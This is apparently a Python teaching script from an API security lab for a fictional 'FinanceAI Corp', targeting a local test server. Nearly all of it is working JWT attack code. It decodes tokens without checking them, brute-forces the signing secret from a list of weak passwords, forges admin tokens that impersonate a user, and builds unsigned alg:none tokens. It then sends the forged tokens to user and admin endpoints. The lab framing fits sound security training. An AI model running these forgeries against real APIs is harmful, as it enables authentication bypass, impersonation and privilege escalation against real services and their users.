# jwt_forge_tool.py
# JWT Attack Tool — demonstrates auth bypass and algorithm confusion
# FinanceAI Corp — Day 03 Lab D — API Security Lab
# MITRE ATLAS: AML.T0045 | OWASP LLM09 | API Auth Bypass

import json
import time
import base64
import hmac
import hashlib
import httpx

API_BASE = "http://localhost:8000"

# ── Helpers (no PyJWT needed) ─────────────────────────────────────────────────

def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

def b64url_decode(s: str) -> bytes:
    s += '=' * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)

def hmac_sha256(key: bytes, msg: bytes) -> bytes:
    return hmac.new(key, msg, hashlib.sha256).digest()


# ── Attack 1: Decode a JWT without the secret ─────────────────────────────────

def decode_jwt_payload(token: str) -> dict:
    """
    Decode a JWT payload WITHOUT verifying signature.
    Any JWT can be decoded — the payload is just base64, not encrypted.
    """
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError("Not a valid JWT (wrong number of parts)")
    header  = json.loads(b64url_decode(parts[0]))
    payload = json.loads(b64url_decode(parts[1]))
    return {"header": header, "payload": payload, "raw_signature": parts[2]}


# ── Attack 2: Brute-force the JWT secret ─────────────────────────────────────

COMMON_SECRETS = [
    "secret", "password", "123456", "jwt_secret", "supersecret",
    "financeai", "financeai2024", "finance2024", "apikey", "admin",
    "changeme", "letmein", "qwerty", "abc123", "token",
    "FinanceAI", "FinanceAI2024", "FINANCEAI2024",
    "finance_secret", "jwt_key", "secret_key", "app_secret",
]

def brute_force_jwt_secret(token: str) -> str | None:
    """
    Try common passwords to find the JWT signing secret.
    Returns the secret if found, None otherwise.
    """
    parts = token.split(".")
    if len(parts) != 3:
        return None
    header_body = f"{parts[0]}.{parts[1]}"
    actual_sig  = parts[2]

    print(f"  [BRUTE FORCE] Trying {len(COMMON_SECRETS)} common secrets...")
    for secret in COMMON_SECRETS:
        expected_sig = b64url_encode(hmac_sha256(secret.encode(), header_body.encode()))
        if expected_sig == actual_sig:
            return secret
    return None


# ── Attack 3: Forge a JWT with any claims ────────────────────────────────────

def forge_jwt(
    user_id:   str,
    username:  str,
    role:      str,
    tier:      str,
    secret:    str,
    expiry_hours: int = 48,
) -> str:
    """
    Forge a JWT with arbitrary claims using a known/guessed secret.
    Can create admin tokens, escalate tier, or impersonate other users.
    """
    payload = {
        "sub":      user_id,
        "username": username,
        "role":     role,
        "tier":     tier,
        "iat":      int(time.time()),
        "exp":      int(time.time()) + (expiry_hours * 3600),
    }
    header  = b64url_encode(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    body    = b64url_encode(json.dumps(payload).encode())
    sig     = b64url_encode(hmac_sha256(secret.encode(), f"{header}.{body}".encode()))
    return f"{header}.{body}.{sig}"


# ── Attack 4: Algorithm confusion — alg:none attack ──────────────────────────

def forge_jwt_alg_none(user_id: str, username: str, role: str, tier: str) -> str:
    """
    Forge a JWT with alg:none — no signature needed.
    Some servers accept unsigned tokens if algorithm is set to 'none'.
    This bypasses authentication entirely without knowing the secret.
    """
    header  = b64url_encode(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    payload = {
        "sub":      user_id,
        "username": username,
        "role":     role,
        "tier":     tier,
        "iat":      int(time.time()),
        "exp":      int(time.time()) + 86400,
    }
    body = b64url_encode(json.dumps(payload).encode())
    # Signature is empty for alg:none
    return f"{header}.{body}."


# ── Test functions against live server ───────────────────────────────────────

def test_forged_token(token: str, label: str) -> dict:
    """Send a forged token to the API and return the result."""
    try:
        r = httpx.get(
            f"{API_BASE}/users/me",
            headers={"Authorization": f"Bearer {token}"},
            timeout=10.0,
        )
        return {"label": label, "status": r.status_code, "response": r.json()}
    except Exception as e:
        return {"label": label, "error": str(e)}

def test_admin_access(token: str, label: str) -> dict:
    """Test if a token can access the admin endpoint."""
    try:
        r = httpx.get(
            f"{API_BASE}/admin/users",
            headers={"Authorization": f"Bearer {token}"},
            timeout=10.0,
        )
        return {
            "label":  label,
            "status": r.status_code,
            "admin_access": r.status_code == 200,
            "response": r.json() if r.status_code in (200, 403) else "error",
        }
    except Exception as e:
        return {"label": label, "error": str(e)}


# ── Main Demonstration ────────────────────────────────────────────────────────

def run_jwt_attacks(legitimate_token: str):
    """
    Run all JWT attacks against a legitimate token.
    Pass in a valid token obtained from /auth/login first.
    """
    print("\n" + "=" * 65)
    print("  JWT ATTACK TOOL — FinanceAI Corp API")
    print("  MITRE ATLAS: AML.T0045 | OWASP API Security Top 10")
    print("=" * 65)

    # ── Step 1: Decode the token ─────────────────────────────────────────────
    print("\n  [ATTACK 1] Decode JWT without signature verification")
    print("  ─────────────────────────────────────────────────────")
    decoded = decode_jwt_payload(legitimate_token)
    print(f"  Header  : {json.dumps(decoded['header'], indent=4)}")
    print(f"  Payload : {json.dumps(decoded['payload'], indent=4)}")
    print(f"  → Role visible: {decoded['payload'].get('role')}")
    print(f"  → Tier visible: {decoded['payload'].get('tier')}")
    print(f"  → User ID:      {decoded['payload'].get('sub')}")

    # ── Step 2: Brute-force secret ───────────────────────────────────────────
    print("\n  [ATTACK 2] Brute-force JWT signing secret")
    print("  ─────────────────────────────────────────────────────")
    found_secret = brute_force_jwt_secret(legitimate_token)
    if found_secret:
        print(f"  ✓ SECRET FOUND: '{found_secret}'")
    else:
        print(f"  ✗ Secret not in wordlist (try extending COMMON_SECRETS)")

    # ── Step 3: Forge admin token ────────────────────────────────────────────
    print("\n  [ATTACK 3] Forge JWT with admin privileges")
    print("  ─────────────────────────────────────────────────────")
    if found_secret:
        forged_admin = forge_jwt(
            user_id="user_001",    # Alice (analyst) gets admin
            username="alice",
            role="admin",          # ← Escalated role
            tier="enterprise",     # ← Escalated tier
            secret=found_secret,
        )
        print(f"  Forged token: {forged_admin[:60]}...")
        result = test_admin_access(forged_admin, "forged_admin")
        status = "✓ SUCCESS — admin access granted" if result.get("admin_access") else "✗ BLOCKED"
        print(f"  Admin access: {status}")
        print(f"  HTTP status : {result.get('status')}")
    else:
        print("  [SKIP] Secret not found, skipping forged admin test")

    # ── Step 4: Alg:none attack ───────────────────────────────────────────────
    print("\n  [ATTACK 4] Algorithm confusion — alg:none (unsigned token)")
    print("  ─────────────────────────────────────────────────────")
    alg_none_token = forge_jwt_alg_none(
        user_id="user_001",
        username="alice_fake",
        role="admin",
        tier="enterprise",
    )
    print(f"  Unsigned token: {alg_none_token[:60]}...")
    result = test_forged_token(alg_none_token, "alg_none_admin")
    status = "✓ ACCEPTED — server accepts unsigned tokens!" if result.get("status") == 200 else "✗ REJECTED"
    print(f"  Server response: {status}")
    print(f"  HTTP status    : {result.get('status')}")

    print("\n  [SUMMARY]")
    print("  JWT attacks reveal the full user privilege structure.")
    print("  A weak or hardcoded secret enables complete auth bypass.")
    print("  Alg:none attacks require no secret at all.")
    print("=" * 65)


if __name__ == "__main__":
    print("Usage:")
    print("  1. Start the API server: uvicorn api_server:app --port 8000")
    print("  2. Get a token: POST /auth/login with api_key")
    print("  3. Call: run_jwt_attacks(your_token)")
    print()
    print("  Or run attack_simulator.py for a full automated demo.")
